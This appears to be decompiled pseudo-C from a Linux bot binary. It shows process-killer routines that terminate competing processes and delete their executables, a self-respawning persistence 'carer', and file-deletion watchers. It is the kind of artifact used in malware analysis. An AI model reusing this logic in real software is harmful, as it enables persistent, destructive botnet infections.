  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  char *local_54;
  int local_50;
  undefined1 *local_4c;
  int local_48;
  uint local_44;
  undefined *local_40;
  code *local_3c;
  code *local_38;
  int local_34;
  int local_30;
  undefined1 *local_2c;
  
  __fd = inotify_init1(0x80);
  if (-1 < (int)__fd) {
    iVar10 = 0;
    for (puVar7 = (undefined4 *)(PTR_PTR_0008ff24 + -0x730); pcVar8 = (char *)*puVar7,
        pcVar8 != (char *)0x0; puVar7 = puVar7 + 1) {
      if (iVar10 == 8) goto LAB_000309b0;
      iVar2 = __stat_time64(pcVar8,acStack_21e0);
      if ((iVar2 == 0) && ((local_21c8 & 0xf000) == 0x4000)) {
        iVar2 = inotify_add_watch(__fd,pcVar8,0x188);
        if (-1 < iVar2) {
          local_a0[iVar10] = iVar2;
          local_c0[iVar10] = (int)pcVar8;
          iVar10 = iVar10 + 1;
        }
      }
    }
    if (iVar10 != 0) {
LAB_000309b0:
      local_44 = __fd >> 5;
      local_48 = 1 << (__fd & 0x1f);
      local_3c = (code *)(PTR_LAB_00090124 + 0x730);
      local_38 = (code *)(PTR_LAB_00090124 + -0x1b8);
LAB_000309e0:
      do {
        do {
          pvVar1 = memset(aiStack_140,0,0x80);
          local_c0[local_44 - 0x20] = local_48;
          local_5c = 0;
          local_60 = 0;
          local_58 = 0;
          local_54 = "tch.desktop";
          iVar2 = __select_time64(__fd + 1,pvVar1,0,0,&local_60);
        } while (iVar2 < 1);
        local_4c = local_11e0;
        local_50 = (*(code *)PTR_read_0008ffb4)(__fd,local_11e0,0x1000);
      } while (local_50 < 1);
      iVar2 = 0;
      local_40 = PTR_PTR_0008ff24;
LAB_00030a98:
      piVar9 = (int *)(local_4c + iVar2);
      iVar2 = iVar2 + 0x10 + piVar9[3];
      if (((piVar9[3] != 0) && (*(char *)(piVar9 + 4) != '\0')) && ((piVar9[1] & 0x188U) != 0)) {
        puVar7 = (undefined4 *)(local_40 + -0x748);
        do {
          piVar5 = local_a0;
          if ((char *)*puVar7 == (char *)0x0) {
            iVar3 = 0;
            goto LAB_00030af8;
          }
          iVar3 = strcmp((char *)(piVar9 + 4),(char *)*puVar7);
          puVar7 = puVar7 + 1;
        } while (iVar3 != 0);
      }
      goto LAB_00030e08;
    }
    (*(code *)PTR_close_0008fecc)(__fd);
  }
  return 0;
  while (iVar3 = iVar3 + 1, iVar3 != iVar10) {
LAB_00030af8:
    iVar6 = *piVar5;
    piVar5 = piVar5 + 1;
    if (iVar6 == *piVar9) {
      pcVar8 = (char *)local_c0[iVar3];
      if (pcVar8 == (char *)0x0) break;
      snprintf(acStack_21e0,0x1000,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2904,pcVar8,
               piVar9 + 4);
      iVar3 = (*local_3c)(acStack_21e0);
      if (iVar3 != 0) break;
      iVar3 = __stat_time64(acStack_21e0,auStack_1e0);
      if ((iVar3 == 0) && (iVar3 = open(acStack_21e0,0), -1 < iVar3)) {
        local_34 = iVar3;
        iVar3 = (*(code *)PTR_read_0008ffb4)(iVar3,auStack_70,0x10);
        (*(code *)PTR_close_0008fecc)(local_34);
        if ((iVar3 == 0x10) &&
           (iVar3 = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,0), -1 < iVar3)) {
          local_2c = auStack_80;
          local_30 = iVar3;
          local_34 = (*(code *)PTR_read_0008ffb4)(iVar3,local_2c,0x10);
          (*(code *)PTR_close_0008fecc)(local_30);
          if ((local_34 == 0x10) && (iVar3 = memcmp(auStack_70,local_2c,0x10), iVar3 == 0)) break;
        }
      }
      iVar3 = (*local_38)(piVar9 + 4,PTR_PTR_0008ff24 + -700);
      if ((iVar3 != 0) ||
         ((((pcVar4 = strstr(pcVar8,PTR_DAT_0008ffd0 + -0x75b4), pcVar4 != (char *)0x0 ||
            (pcVar4 = strstr(pcVar8,PTR_DAT_0008ffd0 + -0x75a8), pcVar4 != (char *)0x0)) ||
           (pcVar8 = strstr(pcVar8,PTR_DAT_0008ffd0 + -0x7578), pcVar8 != (char *)0x0)) &&
          ((iVar3 = __stat_time64(acStack_21e0,auStack_1e0), iVar3 == 0 && ((local_1c8 & 0x40) != 0)
           ))))) {
        unlock_immutable(acStack_21e0);
        (*(code *)PTR_unlink_0008ffb8)(acStack_21e0);
      }
      break;
    }
  }
LAB_00030e08:
  if (local_50 <= iVar2) goto LAB_000309e0;
  goto LAB_00030a98;
}

// ---- contains_blacklist_term.part.0 @ 00030e38 ----

undefined4 contains_blacklist_term_part_0(char *param_1)

{
  char *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(PTR_PTR_0008ff24 + -0x6e0);
  do {
    if ((char *)*puVar2 == (char *)0x0) {
      return 0;
    }
    pcVar1 = strstr(param_1,(char *)*puVar2);
    puVar2 = puVar2 + 1;
  } while (pcVar1 == (char *)0x0);
  return 1;
}

// ---- ntk_hostile_exe @ 00030ea4 ----

bool ntk_hostile_exe(char *param_1)

{
  char *pcVar1;
  size_t sVar2;
  int iVar3;
  
  if (*param_1 == '\0') {
    return false;
  }
  pcVar1 = strstr(param_1,PTR_DAT_0008ffd0 + -0x7570);
  if (pcVar1 == (char *)0x0) {
    sVar2 = strlen(param_1);
    iVar3 = is_ephemeral_image(param_1,sVar2);
    if (iVar3 == 0) {
      sVar2 = strlen(param_1);
      iVar3 = is_suspicious_location(param_1,sVar2);
      return iVar3 != 0;
    }
  }
  return true;
}

// ---- ntk_our_tree @ 00030f78 ----

undefined4 ntk_our_tree(int param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  
  iVar1 = ntk_self_pid();
  if (iVar1 == 0) {
    iVar1 = 0xd;
    while ((iVar1 = iVar1 + -1, uVar3 = 0, 1 < param_1 && (iVar1 != 0))) {
      iVar2 = (*(code *)PTR_getpid_0008fed8)();
      if ((iVar2 == param_1) ||
         ((iVar2 = (*(code *)PTR_getppid_00090140)(), param_1 == iVar2 ||
          (iVar2 = ntk_self_pid(param_1), iVar2 != 0)))) goto LAB_00031040;
      param_1 = ntk_ppid();
    }
  }
  else {
LAB_00031040:
    uVar3 = 1;
  }
  return uVar3;
}

// ---- ntk_hostile_intent @ 00031068 ----

bool ntk_hostile_intent(int param_1,char *param_2)

{
  undefined *puVar1;
  int iVar2;
  size_t sVar3;
  undefined4 uVar4;
  char *pcVar5;
  int iVar6;
  int *piVar7;
  char *pcVar8;
  undefined4 *puVar9;
  undefined4 *puVar10;
  
  if (*param_2 == '\0') {
    return false;
  }
  if (param_1 < 2) {
    return false;
  }
  iVar2 = (*(code *)PTR_getpid_0008fed8)();
  if (iVar2 == param_1) {
    return false;
  }
  iVar2 = (*(code *)PTR_getppid_00090140)();
  if (iVar2 == param_1) {
    return false;
  }
  iVar2 = ntk_self_pid(param_1);
  if (iVar2 != 0) {
    return false;
  }
  if (*param_2 == '\0') {
    return false;
  }
  sVar3 = strlen(param_2);
  piVar7 = (int *)(PTR_PTR_0008ff24 + -0x488);
  while (*piVar7 != 0) {
    iVar2 = util_stristr(param_2,sVar3);
    piVar7 = piVar7 + 1;
    if (iVar2 != -1) {
      return true;
    }
  }
  puVar9 = (undefined4 *)(PTR_PTR_0008ff24 + -0x4a0);
  while (pcVar8 = (char *)*puVar9, puVar10 = (undefined4 *)PTR_g_install_candidates_0009018c,
        pcVar8 != (char *)0x0) {
    if (*pcVar8 == '\0') {
LAB_00031290:
      puVar9 = puVar9 + 1;
    }
    else {
      iVar2 = util_stristr(param_2,sVar3,pcVar8);
      if (iVar2 != -1) {
        return true;
      }
      pcVar5 = strrchr(pcVar8,0x2f);
      if (pcVar5 != (char *)0x0) {
        pcVar8 = pcVar5 + 1;
      }
      if (*pcVar8 == '\0') goto LAB_00031290;
      iVar2 = util_stristr(param_2,sVar3,pcVar8);
      puVar9 = puVar9 + 1;
      if (iVar2 != -1) {
        return true;
      }
    }
  }
  while (pcVar8 = (char *)*puVar10, puVar9 = (undefined4 *)PTR_g_nd_candidates_00090190,
        pcVar8 != (char *)0x0) {
    pcVar5 = strrchr(pcVar8,0x2f);
    if (pcVar5 != (char *)0x0) {
      pcVar8 = pcVar5 + 1;
    }
    if (*pcVar8 == '\0') {
      puVar10 = puVar10 + 1;
    }
    else {
      iVar2 = util_stristr(param_2,sVar3,pcVar8);
      puVar10 = puVar10 + 1;
      if (iVar2 != -1) {
        return true;
      }
    }
  }
  while (pcVar8 = (char *)*puVar9, pcVar8 != (char *)0x0) {
    pcVar5 = strrchr(pcVar8,0x2f);
    if (pcVar5 != (char *)0x0) {
      pcVar8 = pcVar5 + 1;
    }
    if (*pcVar8 == '\0') {
      puVar9 = puVar9 + 1;
    }
    else {
      iVar2 = util_stristr(param_2,sVar3,pcVar8);
      puVar9 = puVar9 + 1;
      if (iVar2 != -1) {
        return true;
      }
    }
  }
  if (*param_2 == '\0') {
    return false;
  }
  sVar3 = strlen(param_2);
  puVar1 = PTR_PTR_0008ff24;
  puVar9 = (undefined4 *)(PTR_PTR_0008ff24 + 0x7060);
  for (iVar2 = 0; iVar2 < *(int *)(puVar1 + 0x705c); iVar2 = iVar2 + 1) {
    iVar6 = ntk_pid_in_cmdline(param_2,sVar3,*puVar9);
    puVar9 = puVar9 + 1;
    if (iVar6 != 0) goto LAB_000313dc;
  }
  uVar4 = (*(code *)PTR_getpid_0008fed8)();
  iVar2 = ntk_pid_in_cmdline(param_2,sVar3,uVar4);
  if (iVar2 == 0) {
    uVar4 = (*(code *)PTR_getppid_00090140)();
    iVar2 = ntk_pid_in_cmdline(param_2,sVar3,uVar4);
    if (iVar2 == 0) {
      return false;
    }
  }
LAB_000313dc:
  if (*param_2 == '\0') {
    return false;
  }
  sVar3 = strlen(param_2);
  iVar2 = strncmp(param_2,PTR_DAT_0008ffd0 + -0x7510,4);
  if (iVar2 == 0) {
    if (param_2[4] == ' ') {
      return true;
    }
    if (param_2[4] == '-') {
      return true;
    }
  }
  iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7564);
  if (iVar2 != -1) {
    return true;
  }
  iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x755c);
  if ((((iVar2 == -1) &&
       (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7554), iVar2 == -1)) &&
      (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x754c), iVar2 == -1)) &&
     (((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7544), iVar2 == -1 &&
       (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x753c), iVar2 == -1)) &&
      ((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7534), iVar2 == -1 &&
       ((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x752c), iVar2 == -1 &&
        (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7524), iVar2 == -1)))))))) {
    iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x751c);
    if (iVar2 != -1) {
      return true;
    }
    iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7514);
    if (iVar2 != -1) {
      return true;
    }
    iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7508);
    if ((((iVar2 == -1) &&
         (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7500), iVar2 == -1)) &&
        (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74f0), iVar2 == -1)) &&
       (((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74e0), iVar2 == -1 &&
         (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74cc), iVar2 == -1)) &&
        ((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74c4), iVar2 == -1 &&
         ((iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74bc), iVar2 == -1 &&
          (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74b4), iVar2 == -1)))))))) {
      iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74ac);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74a8);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x74a0);
      if (((iVar2 == -1) &&
          (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7498), iVar2 == -1)) &&
         (iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x748c), iVar2 == -1)) {
        iVar2 = util_stristr(param_2,sVar3,PTR_DAT_0008ffd0 + -0x7484);
        return iVar2 != -1;
      }
    }
  }
  return true;
}

// ---- ntk_kthread_prefix @ 00031808 ----

undefined4 ntk_kthread_prefix(char *param_1)

{
  size_t __n;
  int iVar1;
  char *__s;
  undefined4 *puVar2;
  
  if (*param_1 == '\0') {
    return 0;
  }
  puVar2 = (undefined4 *)(PTR_PTR_0008ff24 + -0x780);
  do {
    __s = (char *)*puVar2;
    if (__s == (char *)0x0) {
      return 0;
    }
    __n = strlen(__s);
    iVar1 = strncmp(param_1,__s,__n);
    puVar2 = puVar2 + 1;
  } while (iVar1 != 0);
  return 1;
}

// ---- FUN_00031890 @ 00031890 ----

undefined4 FUN_00031890(void)

{
  size_t __n;
  int in_v0;
  undefined4 *unaff_s0;
  char *unaff_s1;
  char *pcStack00000018;
  
  while( true ) {
    unaff_s0 = unaff_s0 + 1;
    if (in_v0 == 0) {
      return 1;
    }
    pcStack00000018 = (char *)*unaff_s0;
    if (pcStack00000018 == (char *)0x0) break;
    __n = strlen(pcStack00000018);
    in_v0 = strncmp(unaff_s1,pcStack00000018,__n);
  }
  return 0;
}

// ---- ntk_ring_add @ 000318b0 ----

void ntk_ring_add(undefined4 param_1)

{
  undefined *puVar1;
  int iVar2;
  
  iVar2 = ntk_ring_has();
  puVar1 = PTR_PTR_0008ff24;
  if (iVar2 == 0) {
    iVar2 = *(int *)(PTR_PTR_0008ff24 + 0x6c58);
    if (0xff < iVar2) {
      memmove(PTR_PTR_0008ff24 + 0x6c5c,PTR_PTR_0008ff24 + 0x6c60,0x3fc);
      *(int *)(puVar1 + 0x6c58) = iVar2 + -1;
    }
    iVar2 = *(int *)(puVar1 + 0x6c58);
    *(int *)(puVar1 + 0x6c58) = iVar2 + 1;
    *(undefined4 *)(puVar1 + iVar2 * 4 + 0x6c5c) = param_1;
  }
  return;
}

// ---- fd_still_alive @ 00031968 ----

bool fd_still_alive(int param_1)

{
  int iVar1;
  socklen_t local_10;
  undefined1 auStack_c [8];
  
  if (-1 < param_1) {
    local_10 = 4;
    iVar1 = getsockopt(param_1,0xffff,0x1007,auStack_c,&local_10);
    return iVar1 == 0;
  }
  return false;
}

// ---- ntk_sysdaemon @ 000319c0 ----

undefined4 ntk_sysdaemon(char *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  
  if (*param_1 == '\0') {
    return 0;
  }
  puVar2 = (undefined4 *)(PTR_PTR_0008ff24 + -0x82c);
  do {
    if ((char *)*puVar2 == (char *)0x0) {
      return 0;
    }
    iVar1 = strcmp(param_1,(char *)*puVar2);
    puVar2 = puVar2 + 1;
  } while (iVar1 != 0);
  return 1;
}

// ---- ntk_verify_daemon_exe @ 00031a4c ----

bool ntk_verify_daemon_exe(char *param_1,char *param_2)

{
  int iVar1;
  size_t __n;
  int iVar2;
  undefined4 *__dest;
  undefined4 local_120 [64];
  char *local_20;
  
  if (*param_2 == '\0') {
    return true;
  }
  __dest = local_120;
  memcpy(__dest,PTR_PTR_0008ff24 + -0x3e0,0x100);
  iVar2 = 0;
  while( true ) {
    if ((char *)*__dest == (char *)0x0) {
      return true;
    }
    iVar1 = strcmp(param_1,(char *)*__dest);
    __dest = __dest + 2;
    if (iVar1 == 0) break;
    iVar2 = iVar2 + 1;
  }
  local_20 = (char *)local_120[iVar2 * 2 + 1];
  __n = strlen(local_20);
  iVar2 = strncmp(param_2,local_20,__n);
  return iVar2 == 0;
}

// ---- ntk_carer.part.0 @ 00031b4c ----

void ntk_carer_part_0(__pid_t param_1)

{
  undefined *puVar1;
  int iVar2;
  char *pcVar3;
  __pid_t _Var4;
  undefined4 uVar5;
  int iVar6;
  char *local_3020;
  undefined4 local_301c;
  undefined1 auStack_2020 [4096];
  char acStack_1020 [4100];
  
  (*(code *)PTR_setsid_0008feb8)();
  prctl(0xf,PTR_DAT_0008ffd0 + -0x63dc);
  iVar2 = 0;
  do {
    iVar6 = iVar2 + 1;
    (*(code *)PTR_close_0008fecc)(iVar2);
    puVar1 = PTR_DAT_0008ffd0;
    iVar2 = iVar6;
  } while (iVar6 != 0x400);
  snprintf(acStack_1020,0x1000,PTR_DAT_0008ffd0 + -0x5494,PTR_DAT_00090148 + -0x6d94);
  iVar2 = (*(code *)PTR_readlink_0008ff90)
                    (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,auStack_2020,0xfff);
  if (iVar2 < 1) {
    uVar5 = 0;
  }
  else {
    auStack_2020[iVar2] = 0;
    iVar2 = inotify_init1(0x80);
    if (-1 < iVar2) {
      snprintf((char *)&local_3020,0x1000,puVar1 + -0x5494,acStack_1020);
      pcVar3 = strrchr((char *)&local_3020,0x2f);
      if (pcVar3 != (char *)0x0) {
        *pcVar3 = '\0';
      }
      inotify_add_watch(iVar2,(char *)&local_3020,0x240);
    }
    while( true ) {
      do {
        (*(code *)PTR_sleep_0008ff14)(0x1e);
        iVar6 = (*(code *)PTR_access_00090028)(acStack_1020,0);
        if (iVar6 != 0) {
          ntk_copy_file(auStack_2020,acStack_1020);
        }
        if (-1 < iVar2) {
          do {
            iVar6 = (*(code *)PTR_read_0008ffb4)(iVar2,&local_3020,0x1000);
          } while (0 < iVar6);
          iVar6 = (*(code *)PTR_access_00090028)(acStack_1020,0);
          if (iVar6 != 0) {
            ntk_copy_file(auStack_2020,acStack_1020);
          }
        }
        iVar6 = kill(param_1,0);
      } while (iVar6 == 0);
      iVar6 = (*(code *)PTR_access_00090028)(acStack_1020,1);
      uVar5 = 0;
      if (iVar6 != 0) goto LAB_00031c1c;
      _Var4 = fork();
      if (_Var4 == 0) break;
      if (0 < _Var4) {
        param_1 = _Var4;
      }
    }
    local_301c = 0;
    local_3020 = acStack_1020;
    execv(acStack_1020,&local_3020);
    uVar5 = 1;
  }
LAB_00031c1c:
  (*(code *)PTR__exit_0008ff20)(uVar5);
  return;
}

// ---- ntk_carer @ 00031dd4 ----

void ntk_carer(undefined4 param_1)

{
  __pid_t _Var1;
  
  _Var1 = fork();
  if ((_Var1 < 1) && (_Var1 != -1)) {
    ntk_carer_part_0(param_1);
  }
  return;
}

// ---- ntk_mnt_ns.constprop.0 @ 00031e34 ----

void ntk_mnt_ns_constprop_0(undefined4 param_1,int param_2)

{
  int iVar1;
  char acStack_50 [64];
  char *local_10;
  
  local_10 = acStack_50;
  snprintf(local_10,0x40,PTR_DAT_0008ffd0 + -0x70ac,param_1);
  iVar1 = (*(code *)PTR_readlink_0008ff90)(local_10,param_2,0x7f);
  if (0 < iVar1) {
    *(undefined1 *)(param_2 + iVar1) = 0;
  }
  return;
}

// ---- ntk_read_exe.constprop.0 @ 00031ea8 ----

int ntk_read_exe_constprop_0(undefined4 param_1,undefined1 *param_2)

{
  int iVar1;
  char acStack_50 [64];
  char *local_10;
  
  local_10 = acStack_50;
  snprintf(local_10,0x40,PTR_DAT_0008ffd0 + -0x709c,param_1);
  iVar1 = (*(code *)PTR_readlink_0008ff90)(local_10,param_2,0xfff);
  if (iVar1 < 1) {
    *param_2 = 0;
    iVar1 = 0;
  }
  else {
    param_2[iVar1] = 0;
  }
  return iVar1;
}

// ---- ntk_group_kill @ 00031f2c ----

void ntk_group_kill(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char acStack_2028 [4096];
  char local_1028 [4100];
  
  iVar1 = (*(code *)PTR_getpgid_000901a4)();
  if ((1 < iVar1) && (iVar2 = (*(code *)PTR_getpgrp_000901a8)(), iVar2 != iVar1)) {
    kill(-iVar1,9);
  }
  ntk_kill_repeatedly(param_1);
  iVar1 = ntk_read_exe_constprop_0(param_1,local_1028);
  if ((iVar1 != 0) && (local_1028[0] != '\0')) {
    iVar1 = ntk_ppid(param_1);
    iVar2 = 9;
    while ((iVar2 = iVar2 + -1, 1 < iVar1 && (iVar2 != 0))) {
      iVar3 = ntk_read_exe_constprop_0(iVar1,acStack_2028);
      if ((iVar3 != 0) && (iVar3 = strcmp(acStack_2028,local_1028), iVar3 == 0)) {
        ntk_kill_repeatedly(iVar1);
        ntk_ring_add(iVar1);
      }
      iVar1 = ntk_ppid(iVar1);
    }
  }
  return;
}

// ---- ntk_kill_everything @ 000320d8 ----

void ntk_kill_everything(int param_1)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  uint uVar4;
  char *__nptr;
  int iVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  int local_50b8 [4096];
  char local_10b8 [4096];
  char acStack_b8 [128];
  code *local_38;
  code *local_34;
  char *local_30;
  
  ntk_group_kill();
  puVar2 = PTR_DAT_0008ffd0;
  local_38 = (code *)(PTR_LAB_00090124 + -0xa7c);
  local_34 = (code *)(PTR_LAB_00090124 + -0x2510);
  local_50b8[0] = param_1;
  iVar5 = 1;
  iVar8 = 0;
  piVar7 = local_50b8;
  do {
    iVar6 = *piVar7;
    iVar8 = iVar8 + 1;
    if (iVar6 < 1) {
LAB_00032280:
      bVar1 = iVar8 < iVar5;
    }
    else {
      (*local_38)(iVar6);
      local_30 = acStack_b8;
      snprintf(local_30,0x80,puVar2 + -0x708c,iVar6,iVar6);
      __nptr = local_10b8;
      iVar3 = (*local_34)(local_30,__nptr,0x1000);
      bVar1 = iVar8 < iVar5;
      if (0 < iVar3) {
        while (*__nptr != '\0') {
          while( true ) {
            uVar4 = (int)*__nptr - 9;
            if (0x17 < (uVar4 & 0xff)) break;
            if ((-0x800014 >> (uVar4 & 0x1f) & 1U) != 0) goto LAB_00032208;
            __nptr = __nptr + 1;
          }
          bVar1 = iVar8 < iVar5;
          if (*__nptr == 0) goto LAB_00032284;
LAB_00032208:
          iVar3 = atoi(__nptr);
          if (((1 < iVar3) && (iVar6 != iVar3)) && (iVar5 < 0x1000)) {
            local_50b8[iVar5] = iVar3;
            iVar5 = iVar5 + 1;
          }
          while ((uVar4 = (int)*__nptr - 9, *__nptr != 0 &&
                 ((0x17 < (uVar4 & 0xff) || ((0x800013U >> (uVar4 & 0x1f) & 1) == 0))))) {
            __nptr = __nptr + 1;
          }
        }
        goto LAB_00032280;
      }
    }
LAB_00032284:
    piVar7 = piVar7 + 1;
    if (!bVar1) {
      return;
    }
  } while( true );
}

// ---- ntk_fake_kthread.part.0 @ 000322c4 ----

void ntk_fake_kthread_part_0(undefined4 param_1)

{
  int iVar1;
  undefined1 auStack_1008 [4096];
  
  iVar1 = ntk_read_exe_constprop_0(param_1,auStack_1008);
  if (iVar1 != 0) {
    ntk_hostile_exe(auStack_1008);
  }
  return;
}

// ---- ntk_fake_kthread @ 00032324 ----

undefined4 ntk_fake_kthread(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  char local_e0 [128];
  char acStack_60 [64];
  char *local_20;
  
  iVar1 = ntk_kthread_prefix(param_2);
  local_20 = acStack_60;
  if (iVar1 == 0) {
    return 0;
  }
  snprintf(local_20,0x40,PTR_DAT_0008ffd0 + -0x7070,param_1);
  pcVar2 = (char *)open(local_20,0);
  iVar1 = 0;
  if (-1 < (int)pcVar2) {
    local_20 = pcVar2;
    do {
      iVar3 = (*(code *)PTR_read_0008ffb4)(local_20,local_e0,0x80);
      iVar5 = 0;
      pcVar2 = local_e0;
      if (iVar3 < 1) break;
      do {
        if (*pcVar2 == '\n') {
          iVar1 = iVar1 + 1;
        }
        iVar5 = iVar5 + 1;
        pcVar2 = local_e0 + iVar5;
      } while (iVar3 != iVar5);
    } while (iVar1 < 2);
    close((int)local_20);
    if (iVar1 != 0) {
      return 1;
    }
  }
  uVar4 = ntk_fake_kthread_part_0(param_1);
  return uVar4;
}

// ---- ntk_wipe_exe @ 0003246c ----

void ntk_wipe_exe(undefined4 param_1)

{
  int iVar1;
  char local_1008 [4096];
  
  iVar1 = ntk_read_exe_constprop_0(param_1,local_1008);
  if (((iVar1 != 0) && (local_1008[0] != '\0')) && (iVar1 = ntk_hostile_exe(local_1008), iVar1 != 0)
     ) {
    unlock_immutable(local_1008);
    (*(code *)PTR_unlink_0008ffb8)(local_1008);
  }
  return;
}

// ---- ntk_shadow_sweep @ 00032514 ----

void ntk_shadow_sweep(void)

{
  FILE *__stream;
  char *pcVar1;
  char *pcVar2;
  long lVar3;
  int iVar4;
  undefined4 *puVar5;
  char local_268 [512];
  undefined1 auStack_68 [64];
  char *local_28 [2];
  undefined1 *local_20;
  
  __stream = fopen64(PTR_DAT_0008ffd0 + -0x7060,
                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e4);
  if (__stream != (FILE *)0x0) {
LAB_00032574:
    pcVar1 = fgets_unlocked(local_268,0x200,__stream);
    if (pcVar1 != (char *)0x0) {
      puVar5 = (undefined4 *)(PTR_PTR_0008ff24 + -0x840);
      do {
        if ((char *)*puVar5 == (char *)0x0) goto LAB_00032574;
        pcVar2 = strstr(local_268,(char *)*puVar5);
        puVar5 = puVar5 + 1;
        pcVar1 = local_268;
      } while (pcVar2 == (char *)0x0);
      do {
        do {
          while( true ) {
            local_28[0] = pcVar1;
            if (*local_28[0] == 0) goto LAB_00032574;
            if (((int)*local_28[0] - 0x30U & 0xff) < 10) break;
            pcVar1 = local_28[0] + 1;
          }
          lVar3 = strtol(local_28[0],local_28,10);
          pcVar1 = local_28[0];
        } while (0xfffd < lVar3 - 2U);
        iVar4 = ntk_ring_has(lVar3);
        pcVar1 = local_28[0];
      } while ((((iVar4 != 0) ||
                (local_20 = auStack_68, iVar4 = read_comm_by_pid(), pcVar1 = local_28[0], iVar4 == 0
                )) || (iVar4 = ntk_kthread_prefix(local_20), pcVar1 = local_28[0], iVar4 == 0)) ||
              (iVar4 = ntk_fake_kthread(lVar3,local_20), pcVar1 = local_28[0], iVar4 == 0));
      ntk_wipe_exe(lVar3);
      ntk_kill_everything(lVar3);
      ntk_ring_add(lVar3);
      goto LAB_00032574;
    }
    fclose(__stream);
  }
  return;
}

// ---- ntk_randstr.constprop.0 @ 00032740 ----
void ntk_randstr_constprop_0(int param_1)

{
  undefined *puVar1;
  __pid_t _Var2;
  uint uVar3;
  int iVar4;
  ssize_t sVar5;
  uint extraout_v1;
  undefined1 *puVar6;
  uint local_30;
  uint local_2c;
  int local_28;
  
  __time64(0);
  _Var2 = getpid();
  uVar3 = rand_next();
  local_2c = _Var2 << 0x10 ^ uVar3 ^ extraout_v1;
  iVar4 = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a38,0);
  if (-1 < iVar4) {
    local_28 = iVar4;
    sVar5 = read(iVar4,&local_30,4);
    if (sVar5 == 4) {
      local_2c = local_2c ^ local_30;
    }
    close(local_28);
  }
  puVar1 = PTR_DAT_0008ffd0;
  iVar4 = 0;
  do {
    uVar3 = rand_r(&local_2c);
    puVar6 = (undefined1 *)(param_1 + iVar4);
    iVar4 = iVar4 + 1;
    *puVar6 = puVar1[uVar3 % 0x24 - 0x5408];
  } while (iVar4 != 0x17);
  *(undefined1 *)(param_1 + 0x17) = 0;
  return;
}

// ---- do_chattr_bin.constprop.0 @ 000328b0 ----

void do_chattr_bin_constprop_0(char *param_1)

{
  __pid_t __pid;
  int __fd;
  
  __pid = fork();
  if (__pid == 0) {
    __fd = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,2);
    if (__fd != -1) {
      dup2(__fd,0);
      dup2(__fd,1);
      dup2(__fd,2);
      if (2 < __fd) {
        close(__fd);
      }
    }
    execl(param_1,PTR_DAT_0008ffd0 + -0x7524,PTR_DAT_0008ffd0 + -0x704c,PTR_PTR_0008ff24 + 0x7160,0)
    ;
    _exit(0);
  }
  if (0 < __pid) {
    waitpid(__pid,(int *)0x0,1);
    return;
  }
  return;
}

// ---- ntk_stat_sgrp.constprop.0 @ 000329ec ----

undefined4
ntk_stat_sgrp_constprop_0
          (undefined4 param_1,undefined4 *param_2,undefined4 *param_3,undefined4 *param_4)

{
  ssize_t sVar1;
  char *pcVar2;
  char *pcVar3;
  char **ppcVar4;
  char acStack_280 [512];
  char acStack_80 [64];
  char *local_40 [4];
  char *local_30 [2];
  char *local_28;
  
  local_28 = acStack_80;
  snprintf(local_28,0x40,PTR_DAT_0008ffd0 + -0x770c,param_1);
  local_28 = (char *)open(local_28,0);
  if (-1 < (int)local_28) {
    sVar1 = read((int)local_28,acStack_280,0x1ff);
    close((int)local_28);
    if (0 < sVar1) {
      acStack_280[sVar1] = '\0';
      pcVar2 = strrchr(acStack_280,0x29);
      if (pcVar2 != (char *)0x0) {
        ppcVar4 = local_40;
        pcVar2 = pcVar2 + 1;
        while( true ) {
          for (; *pcVar2 == ' '; pcVar2 = pcVar2 + 1) {
          }
          pcVar3 = (char *)strtol(pcVar2,local_30,10);
          if (pcVar2 == local_30[0]) break;
          *ppcVar4 = pcVar3;
          ppcVar4 = ppcVar4 + 1;
          pcVar2 = local_30[0];
          if (local_30 == ppcVar4) {
            *param_2 = local_40[1];
